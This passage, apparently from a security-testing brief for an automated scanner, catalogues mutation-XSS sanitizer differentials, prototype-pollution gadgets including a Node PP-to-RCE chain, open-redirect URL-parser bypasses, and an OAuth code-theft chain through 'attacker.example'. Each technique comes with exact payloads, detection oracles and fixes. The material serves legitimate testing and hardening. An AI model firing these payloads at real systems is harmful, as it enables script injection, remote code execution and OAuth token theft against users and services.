
The method, in the order that produces findings:

1. **Collect the server transform.** Send a payload to the server endpoint, capture the *sanitized* string
   in the JSON response — not the rendered page. That string is "parse 1 output".
2. **Re-parse it in Chromium, in the exact sink context** (bare `div`, or the app's real wrapper). Assert on
   live nodes, not substrings: `container.querySelector('[onerror],[onload],[onclick],script')`.
3. **Diff the two trees.** If the server's serializer emitted a `</textarea>`, `</style>`, `</xmp>`,
   `</noscript>`, `</title>`, or a `<template>` / `<selectedcontent>` construct, and the browser's tree has
   a node the server never saw, that is the bug.
4. **Confirm execution**, not just node presence: the handler must set the flag. A node with `onerror`
   inside `<template>.content` or a detached fragment is not execution.

Why this works: server-side sanitizers run on jsdom/parse5/x/net-html/Python's html.parser, whose error
recovery and foreign-content rules diverge from Blink. The DOMPurify maintainers say it plainly: "jsdom's
parser is not a browser parser, and several of these classes — mutation XSS and namespace confusion above
all — depend on real-browser parser behavior that jsdom does not reproduce." (wiki, 2026-09-09).

| # | Differential | Exact probe | Oracle | Positive control | Kill | Source |
|---|---|---|---|---|---|---|
| 3.4.1 | Raw-text wrapper re-contextualization | Server sanitizes `<img src=x alt="</xmp><img src=x onerror=…>">`, app renders `'<xmp>'+clean+'</xmp>'` | Reparse in Chromium → 2 `<img>`, one with `onerror`, flag `1` | Same payload rendered into `<div>` → 1 `<img>`, no `onerror` | Don't concatenate sanitized output into a raw-text wrapper; sanitize in the final context | CVE-2026-3126 GHSA-h8r8-wccr-v5f2 (Fluid Attacks), 2026-03-25 |
| 3.4.2 | `noscript` parsing flips with scripting | Sanitize on the server (scripting off → `noscript` content parsed as HTML), serve to a browser (scripting on → `noscript` is raw text) | The two trees differ; a `<p title="</noscript><img …>">` escapes | Same string parsed with `DOMParser.parseFromString(html,'text/html')` in-page vs the server output → diff | Compare trees, not strings; forbid `noscript` in the allow-list | DOMPurify wiki §5 (2026-09-09); CVE-2020-6802 |
| 3.4.3 | Depth flattening | `'<svg>'.repeat(8192) + '<style><img src=x onerror=…></style>'` | Source nesting ≠ DOM ancestry; flattened nodes land as siblings and the style/img become active | 100-deep nest → inert | Depth cap or namespace-validity check; test the *inserted* DOM | DOMPurify wiki §6 (Blink/WebKit cap at 512) |
| 3.4.4 | `<template>` / shadow content not walked | `<template><img src=x onerror=…></template>` then `appendChild(template.content)` | flag `1` after the content is adopted, though the sanitized string looked clean | Sanitizer stripping the inner `<img>` → flag stays undefined | Sanitizer must walk `template.content` and declared shadow roots | DOMPurify GHSA-rp9w-3fw7-7cwq (2026-05-27) |
| 3.4.5 | `<selectedcontent>` re-clone (Chrome 150+) | `<select><button><selectedcontent></selectedcontent></button><option>…</option></select>` inside sanitized HTML | 3.4.4 was vulnerable; this is "engine-deferred mutation" | 3.4.5+ forbids the element unless opted in | Upgrade ≥3.4.5 | CVE-2026-47423 GHSA-87xg-pxx2-7hvx (2026-06-01); Chrome reports `'selectedcontent' in select` = true **[VERIFIED-RUN]** |

---

## 4. Prototype pollution

### 4.1 Client-side sources

| # | Source | Exact probe | Oracle | Positive control | Kill | Source |
|---|---|---|---|---|---|---|
| 4.1.1 | URL query parser (`qs`-style) | `?__proto__[polluted]=1`, then `?constructor[prototype][polluted]=1`, then `?a[__proto__][polluted]=1` | `Object.prototype.polluted === '1'` in the page; or the app's merge result shows the property | Send `?x=1` → `Object.prototype.polluted` is `undefined` | `qs` `allowPrototypes:false` (default), null-prototype objects, `Object.create(null)` | PortSwigger server-side PP research (2023-02-15) on `JSON.parse` `__proto__` behaviour; **[VERIFIED-RUN]** for the canary below |
| 4.1.2 | `JSON.parse` + deep merge / reviver | `{"__proto__":{"polluted":"1"}}` posted to a deep-merge endpoint | `({}).polluted === '1'` | `{"x":{"polluted":"1"}}` → not on the prototype | `Object.hasOwn` checks before assignment; reject `__proto__`/`constructor`/`prototype` keys | Securitum (2020-08-18) https://securitum.com/prototype-pollution-and-bypassing-client-side-html-sanitizers.html |
| 4.1.3 | lodash `_.merge` / `_.defaultsDeep` | 4.17.20 and below: `{"__proto__":{"polluted":"1"}}`; **4.17.21 is fixed for `merge`** but 4.17.21–4.17.22 are still hit by the `unset`/`omit`/`pullAt` deletion bugs | `({}).polluted` | Non-lodash merge on the same input | lodash ≥**4.18.1** (CVE-2025-13465 fixed in 4.17.23; CVE-2026-2950 array-path bypass fixed in 4.18.1) | GHSA-xxjr-mmjv-4gpg (2026-01-21), GHSA-f23m-r3pf-42rh (2026-04-01) |
| 4.1.4 | `jQuery.extend(true, …)` | jQuery <3.4.0: `$.extend(true,{},JSON.parse('{"__proto__":{"polluted":"1"}}'))` | `({}).polluted` | jQuery ≥3.4.0 on the same input | jQuery ≥3.4.0 (CVE-2019-11358); also CVE-2020-11022 / 11023 fixed in 3.5.0 | GHSA-6c3j-c64m-qhgq; CVE-2020-11022 GHSA-gxr4-xjj5-5px2 |
| 4.1.5 | `Object.assign` with `__proto__` | `Object.assign({}, JSON.parse('{"__proto__":{"x":1}}'))` | — | — | **Does not pollute** `Object.prototype` — `Set` on `__proto__` mutates the target's prototype, not `Object.prototype`. Do not ship as a source | ECMAScript `Object.assign` uses `Set`; **[UNVERIFIED]** in-browser this run |

**Canary oracle (client-side, zero side effects)** — run before any gadget work:

```js
// inject pre-boot; the canary is a getter so *reads* are observable
Object.defineProperty(Object.prototype, '__metis_canary', {
  configurable: true,
  get() { window.__metis_pp_hits = (window.__metis_pp_hits||0)+1; return 'CANARY'; }
});
// after the probe:
({}).__metis_canary === 'CANARY' && window.__metis_pp_hits > 0
```

Why a getter beats a value: a plain `Object.prototype.x=1` can be set by a merge on a *copy* and never be
read; the getter only fires when the app *reads through* the prototype chain, which is the actual
precondition for a gadget. Pair it with a value canary (`Object.prototype.polluted='1'`, read via
`({}).polluted`) so you can distinguish "pollution happened" from "pollution is reachable".

### 4.2 Gadget table (client-side)

| Gadget | Pollute | Then | Observable | Status |
|---|---|---|---|---|
| DOMPurify `CUSTOM_ELEMENT_HANDLING` | `Object.prototype.tagNameCheck=/.*/; Object.prototype.attributeNameCheck=/.*/` | `DOMPurify.sanitize('<x-x onfocus=… tabindex=0 autofocus>')` into `innerHTML` | handler survives | **measured: bypass on 3.2.3, clean on 3.2.4+** |
| DOMPurify `USE_PROFILES` | `Array.prototype` push of a tag name (CVE-2026-65913) | `sanitize(x,{USE_PROFILES:{html:true}})` | event handlers survive | fixed 3.3.2 |
| DOMPurify depth | `Object.prototype.__depth = 0` (CVE-2024-45801) | deeply nested mXSS payload | — | **my 600-deep run crashed the renderer** — DoS-shaped, do not run against production |
| Vue 2 runtime compiler | `Object.prototype.template` / `render` | — | — | **[UNVERIFIED]**, no working chain this run |
| EJS / Handlebars | see §4.3 | | | server-side, see the advisory table |

Handlebars client-side status (from OSV, read 2026-11-27): CVE-2026-33916 "Prototype Pollution Leading to
XSS through Partial Template Injection", affected 4.0.0–<4.7.9, published 2026-03-26. Six further 2026
advisories cover AST type confusion / JS injection (CVE-2026-33937, -33938, -33940, -33941, -106444,
-106446). EJS: CVE-2022-29078 (template injection via `outputFunctionName`/`escapeFunction` settings).
I did not build a working client-side chain for either — cite the advisory, do not invent the gadget.

### 4.3 Server-side Node.js: PP → RCE

| # | Chain | Exact probe | Oracle | Positive control | Kill | Source |
|---|---|---|---|---|---|---|
| 4.3.1 | `child_process.spawn` options pollution | Pollute `Object.prototype.shell = true`, then trigger any `spawn(cmd, args, opts)` where `opts` is `{}` | Command injection: `args` are joined by a shell, so `args:['x; id']` executes; OOB callback confirms | Same request where the app passes `{shell:false}` explicitly → no execution | Never pass a bare `{}` as options; `Object.freeze`; null-prototype options; `shell:false` explicit | Node docs: `options.shell` "Shell to execute the command with"; `options.env` default `process.env` — https://nodejs.org/api/child_process.html (v26.13.1, read 2026-11-27) |
| 4.3.2 | `NODE_OPTIONS` via `env` | Pollute `Object.prototype.env = {NODE_OPTIONS: '--require /tmp/x.js'}` | Child Node process loads the module | Child spawned with explicit `env: {...}` → not affected | Explicit env allow-list; drop `NODE_OPTIONS` from the child env | Node docs `child_process` `env` option; **[UNVERIFIED]** end-to-end here |
| 4.3.3 | Express `json spaces` detection | `{"__proto__":{"json spaces":10}}` on a merge endpoint, then GET any JSON API | Response JSON gains whitespace/indentation | Before the probe → compact JSON | Express ≥4.17.3 hardened; use as a *detector*, not an exploit | PortSwigger server-side PP research, 2023-02-15 (safe detection methods) |
| 4.3.4 | Express `parameterLimit` / `ignoreQueryPrefix` | `{"__proto__":{"parameterLimit":1}}` then `?a=1&b=2` | `b` becomes undefined in the app's view | Before → both params present | Upgrade / null-prototype config | Same source |
| 4.3.5 | `status` / `body` / `_body` PP → stored XSS | Pollute `body` and `_body` on an app using `res.send(obj)` with a JSON body parser | Response served as `text/html` with the attacker string → reflected XSS | Before → `application/json` | Explicit `res.type('json')`; upgrade Express | PortSwigger, same source ("Request body overwrite" — destructive, lab only) |

**Server-side safety rule:** client-side PP is refreshed on reload; server-side PP persists for the life of
the Node process and `encoding` / `constructor` pollution can kill it. Never probe 4.3.x against production
without an agreed restart window. Mark such rows `destructive: true` so the recipe engine gates them.

---

## 5. Open redirect

All URL-parsing rows measured with `new URL(v, 'https://good.example/base')` in Chromium 159
**[VERIFIED-RUN]**. This is the point: *your allow-list check and the browser's parser must agree*, and
they routinely do not.

| # | Bypass family | Exact probe | What the browser does | Oracle | Positive control | Kill | Source |
|---|---|---|---|---|---|---|---|
| 5.1 | Scheme-relative | `//evil.example` | `https://evil.example/` | `Location: //evil.example` → 302 to evil | `/path` → stays on host | Require a leading `/` and reject `//`; or resolve with `new URL()` then compare `origin` | WHATWG URL, read 2026-11-27 |
| 5.2 | Backslash (special-scheme) | `/\evil.example` (2+ backslashes) or `https://good.example\@evil.example` | `https://evil.example/` — **backslash is treated as `/` in special URLs** | redirect lands on evil | `%5C` in a path segment → 404, no redirect | Reject `\` before parsing; parse first, then compare `host` | WHATWG URL "invalid-reverse-solidus"; **[VERIFIED-RUN]** (`/\\evil.example` resolved to `https://evil.example/`) |
| 5.3 | Userinfo `@` | `https://evil.example\@good.example`, `https://good.example@evil.example` | first → host `evil.example`; second → host `evil.example` too (userinfo `good.example`) | redirect to evil | `https://good.example/@evil.example` → host stays good | Compare `url.hostname`, never the raw string; reject `@` in the value | **[VERIFIED-RUN]** |
| 5.4 | Fragment smuggling | `https://evil.example#@good.example` | host `evil.example`; the `#@good.example` is a fragment — **a naive `endsWith('@good.example')` or `includes('good.example')` check passes** | redirect to evil | `https://good.example/#@evil.example` → host good | String checks on the full URL are invalid; parse first | **[VERIFIED-RUN]** |
| 5.5 | Suffix / subdomain match | `https://good.example.evil.example`, `https://evil-good.example` | hosts are `good.example.evil.example` / `evil-good.example` | redirect to evil | `https://sub.good.example` → allowed | `host === 'good.example' \|\| host.endsWith('.good.example')` — note the **dot** | **[VERIFIED-RUN]** |
| 5.6 | Percent-encoded dot / IDEOGRAPHIC FULL STOP | `https://good.example%2eevil.example`, `https://good.example%E3%80%82evil.example` | both normalize to host `good.example.evil.example` | redirect to evil | `%2e` inside a path → path, not host | Decode then parse then compare; never regex the raw value | **[VERIFIED-RUN]** |
| 5.7 | Tab in host | `https://good.example\t.evil.example` | tab stripped → `good.example.evil.example` | redirect to evil | literal tab in a path → encoded | Strip `\t\r\n` before parse | **[VERIFIED-RUN]** |
| 5.8 | `javascript:` scheme | `javascript:window.__metis_xss=1` | stays `javascript:` | click → flag `1` | server rejects non-http(s) → no redirect | Scheme allow-list **after** parsing | **[VERIFIED-RUN]** for the `javascript:` href executing through `<a>` |
| 5.9 | Relative-path confusion | `https:evil.example` with base `https://good.example/` | resolves to **`https://good.example/evil.example`** — *not* an open redirect | — | — | This one is a **false-positive generator**: it stays on-origin. Do not file it | **[VERIFIED-RUN]** |
| 5.10 | `@` with a port | `http://evil.example:80\@good.example` | host `evil.example` | redirect to evil | — | Same as 5.3 | **[VERIFIED-RUN]** |

### 5.1 OAuth code-theft chain when `redirect_uri` is lax

The chain, from RFC 9700 §4.1.2 / §4.11 (BCP 240, January 2025):

1. Attacker uses a client whose registered `redirect_uri` pattern is `https://client.example/cb?*` — any
   query allowed.
2. `client.example` exposes an open redirector `?redirect_to=`.
3. Attacker sends the victim to
   `/authorize?response_type=code&client_id=…&redirect_uri=https%3A%2F%2Fclient.example%2Fcb%3Fredirect_to%3Dhttps%3A%2F%2Fattacker.example%2Fcb`
4. The code is delivered to `client.example/cb`, which 303s to `attacker.example` — **the code rides the
   Location header**, not a fragment (the fragment variant is the implicit flow).
5. Attacker redeems the code.

| Probe | Oracle | Positive control | Kill | Source |
|---|---|---|---|---|
| Register a client with `redirect_uri=https://client.example/cb` then request `/authorize?...&redirect_uri=https://client.example/cb/../evil` or `/cb?next=//evil.example` | `302 Location:` pointing off-origin, **or** a 302 chain that ends off-origin with `code=` in the final URL | Same request with `redirect_uri` byte-identical to the registered one → 302 to `/cb` only | Exact string match on `redirect_uri` (RFC 9700 §2.1, §4.1.3 — "MUST utilize exact string matching except for port numbers in localhost redirection URIs of native apps") | RFC 9700 §4.1.3, §4.11, §4.17.2 https://www.rfc-editor.org/rfc/rfc9700.html |
| Wildcard-pattern AS: pattern `https://*.somesite.example/*` and attack with `https://attacker.example/.somesite.example` | AS accepts the redirect → 302 to attacker | A pattern-valid but attacker-host value (`https://evil.somesite.example/`) is *by design* accepted — that is the subdomain-takeover variant, not a parser bug | Exact-match registration; if wildcards are unavoidable, constrain to "any character valid for a domain name" | RFC 9700 §4.1.1 (the `.somesite.example` example is quoted from the RFC) |
| Implicit flow with the open redirector | `302 Location: https://attacker.example/` and the **fragment** carries `access_token` | `response_type=code` → no token in the URL at all | Do not use implicit (`response_type=token`); RFC 9700 §2.1.2 "SHOULD NOT" | RFC 9700 §4.1.2, §2.1.2 |

Note the fragment behaviour: RFC 9700 §4.1.2's example ends
`…redirect_uri=…%23access_token%3D[redacted]` → `HTTP/1.1 303 See Other / Location: https://attacker.example/`
→ "The attacker's page at attacker.example can then access the fragment". Fragments survive the redirect;
this is why 5.4 (`https://evil.example#@good.example`) matters for OAuth too.

---

## 6. Dead techniques — do not ship these as 2026 rows

Each entry: what it was, why it is dead, and what replaced it. Keeping this in a `dead` list is what stops
an agent burning budget on 2018 payloads.

| Dead technique | Why dead | Evidence | Replacement |
|---|---|---|---|
| `alert(1)` as the proof | Headless Chromium auto-dismisses dialogs; a passing `alert` proves nothing and is unobservable over CDP without a dialog handler | **[VERIFIED-RUN]** — none of the probes used alert; all oracles above are DOM state | `window.__metis_xss=1` / `document.title` |
| `<script>alert(1)</script>` into `innerHTML` | Scripts inserted via `innerHTML` never execute | **[VERIFIED-RUN]**: `flag:"undefined"`, node present | `<img src=x onerror=…>`, `<svg onload=…>` |
| `javascript:` in `<a href>` written with a literal tab via `setAttribute` | Browser strips the tab and the scheme stays inert in this path — measured `undefined` | **[VERIFIED-RUN]** `a_href_javascript` | Entity-encoded scheme through `innerHTML` worked (`&#106;avascript:` → flag `1`) |
| `window.location` clobbering | `[LegacyUnforgeable]` — cannot be shadowed by a named element | **[VERIFIED-RUN]**: `typeof window.location === 'object'`, `about:blank` | `document.currentScript`, `document.forms`, `form.attributes` |
| `document.cookie` clobbering | Not a named-property target on `Document` | HTML named-access algorithm | — |
| `'unsafe-inline'` as a bypass when a nonce is present | A nonce (or hash) disables `'unsafe-inline'` for that directive | **[VERIFIED-RUN]**: nonce + unsafe-inline → blocked | Find a nonce-less sink, or use the JSONP / host-gadget family |
| `base-uri` hijack when `script-src` has no scheme/host wildcard | `<base href>` only helps if the resulting absolute URL is *allowed* | **[VERIFIED-RUN]**: `script-src 'self'` + base → no request at all | Requires `https:` / `*` / an allowed host in `script-src` |
| `//evil.example` against a server that resolves and compares `Host` | Server-side parsers (Go `net/url`, Java `URI`) treat `//` as a path when no scheme, or reject | **[UNVERIFIED]** this run — treat 5.1 as client-side-only until you see the `Location` header | Test the actual `Location`; families 5.2–5.7 cover server-side |
| AngularJS 1.x sandbox escapes (`{{constructor.constructor(…)()}}`) on Angular ≥2 | Angular 2+ has no expression sandbox and no runtime template compilation in AOT | Angular security guide, read 2026-11-27 | Only relevant if `angular.version.full` shows 1.x, or if the *allow-listed host* serves angular.js (the classic CSP gadget — see 2.2.5) |
| DOMPurify mXSS payloads against ≥3.5.0 (e.g. `<math><mtext><table><mglyph>`) | All representative vectors neutralized; verified clean on 3.2.4 and 3.5.0 | **[VERIFIED-RUN]**; maintainer statement "As of DOMPurify 3.4.15, every attack class … neutralized" | Version-check first; target `IN_PLACE` / hook configs and versions <3.5.0 |
| `if (event.origin == null) return;` as a sender guard | `origin` is always a string. `"null" == null` is **false**, and `"https://evil.example" == null` is also false — so the guard never rejects anything, including the `"null"` origin | **[VERIFIED-RUN]** for `origin === "null"` on sandboxed and `data:` frames; JS `==` semantics are spec-level | Allow-list compare: `if (!ALLOWED.includes(e.origin)) return;` with no null case |
| `BroadcastChannel` as a cross-origin vector | Same-origin only | MDN | Needs a same-origin foothold first |
| `postMessage` to `'*'` as a *finding* on its own | It is a precondition, not an impact: you must show the message carries a secret or drives a sink | RFC 9700 §4.17.2; MDN | File only with the leaked value or the sink observed |

---

## 7. What I could not verify (do not present as findings)

- **bluemonday** 2024–2026 bypass: no OSV entry found; no run performed. **[UNVERIFIED]**
- **nh3**: zero OSV advisories is *absence of evidence*; I did not test a bypass. **[UNVERIFIED]**
- **Vue 2 / EJS / Handlebars client-side PP gadget chains**: the advisories exist (Handlebars
  CVE-2026-33916, fixed 4.7.9; CVE-2026-33937/33938/33940/33941; EJS CVE-2022-29078), but I did not build a
  working end-to-end chain this run. Cite the advisory; do not invent the gadget. **[UNVERIFIED]**
- **`Object.assign` with `__proto__`**: asserted non-polluting from spec `Set` semantics, not run.
  **[UNVERIFIED]**
- **`child_process` PP→RCE via `shell` / `env` / `NODE_OPTIONS`**: mechanism verified from Node docs (the
  options exist, `env` defaults to `process.env`); the end-to-end exploit was not run. **[UNVERIFIED]**
- **`noscript` server-vs-browser differential** (§3.4.2): mechanism documented by DOMPurify's wiki and
  CVE-2020-6802; I did not run a jsdom-vs-Chromium diff this session. **[UNVERIFIED]** for the run.
- Chrome Extension MV2 `script-src-elem` / `script-src-attr` CSP-sanitizer gap (issuetracker 500528267,
  2026-04-07): out of scope for this brief. Noted as a follow-up.

---

## 8. Source index (all read 2026-11-27 unless dated)

- DOMPurify advisories index: https://github.com/cure53/DOMPurify/security/advisories (pages 1–3)
- DOMPurify bypass-history wiki (edited 2026-09-09): https://github.com/cure53/DOMPurify/wiki/Attack-Classes-&-Bypass-History
- DOMPurify releases (3.5.0, 2026-11-22): https://github.com/cure53/DOMPurify/releases
- CVE-2024-47875: https://nvd.nist.gov/vuln/detail/CVE-2024-47875
- CVE-2024-45801 / GHSA-mmhx-hmjr-r674: https://github.com/cure53/DOMPurify/security/advisories/GHSA-mmhx-hmjr-r674
- CVE-2026-41238 / GHSA-v9jr-rg53-9pgp: https://github.com/cure53/DOMPurify/security/advisories/GHSA-v9jr-rg53-9pgp
- CVE-2026-3126 / GHSA-h8r8-wccr-v5f2: https://github.com/cure53/DOMPurify/security/advisories/GHSA-h8r8-wccr-v5f2
- CSP Level 3 WD, 2026-05-05: https://www.w3.org/TR/CSP3/ (§6.7.3.2, §8.2, §5.4, §6.3.1)
- Trusted Types: https://developer.mozilla.org/en-US/docs/Web/API/Trusted_Types_API (modified 2026-05-14)
- `setHTMLUnsafe`: https://developer.mozilla.org/en-US/docs/Web/API/Element/setHTMLUnsafe (modified 2026-03-13)
- `postMessage`: https://developer.mozilla.org/en-US/docs/Web/API/Window/postMessage
- `importmap`: https://developer.mozilla.org/en-US/docs/Web/HTML/Reference/Elements/script/type/importmap (modified 2026-11-05)
- HTML Standard, named access on `Window`: https://html.spec.whatwg.org/multipage/nav-history-apis.html#named-access-on-the-window-object
- HTML Standard, serializing fragments: https://html.spec.whatwg.org/multipage/parsing.html#serialising-html-fragments
- URL Standard: https://url.spec.whatwg.org/#concept-basic-url-parser
- RFC 9700 (BCP 240), Jan 2025: https://www.rfc-editor.org/rfc/rfc9700.html
- PortSwigger: form hijacking CSP bypass (2024-03-05) https://portswigger.net/research/using-form-hijacking-to-bypass-csp
- PortSwigger: blind trust / CSP credential theft (2026-11-11) https://portswigger.net/research/blind-trust-stealing-credentials-through-csp
- PortSwigger: DOM clobbering https://portswigger.net/web-security/dom-based/dom-clobbering
- Securitum: PP and client-side sanitizer bypass (2020-08-18) https://securitum.com/prototype-pollution-and-bypassing-client-side-html-sanitizers.html
- PortSwigger: server-side PP detection (2023-02-15) https://portswigger.net/research/server-side-prototype-pollution
- Doyensec: CSPT2CSRF (2024-07-02) https://blog.doyensec.com/2024/07/02/cspt2csrf.html
- Webpack CVE-2024-43788: https://github.com/webpack/webpack/security/advisories/GHSA-4vvj-4cpr-p986
- Rollup CVE-2024-47068: https://github.com/rollup/rollup/security/advisories/GHSA-gcx4-mw62-g8wm
- Vite CVE-2024-45812: GHSA-64vr-g452-qvp3 (OSV: 5.4.6 / 5.3.6 / 5.2.14 / 5.1.8 / 4.5.4 / 3.2.11)
- Next.js CVE-2026-44580: https://github.com/vercel/next.js/security/advisories/GHSA-gx5p-jg67-6x7h
- Node child_process: https://nodejs.org/api/child_process.html (v26.13.1)
- Angular security: https://angular.dev/best-practices/security
- Vue `v-html`: https://vuejs.org/api/built-in-directives.html#v-html
- Svelte `{@html}`: https://svelte.dev/docs/svelte/@html
- OSV API (version ground truth): https://api.osv.dev/v1/query
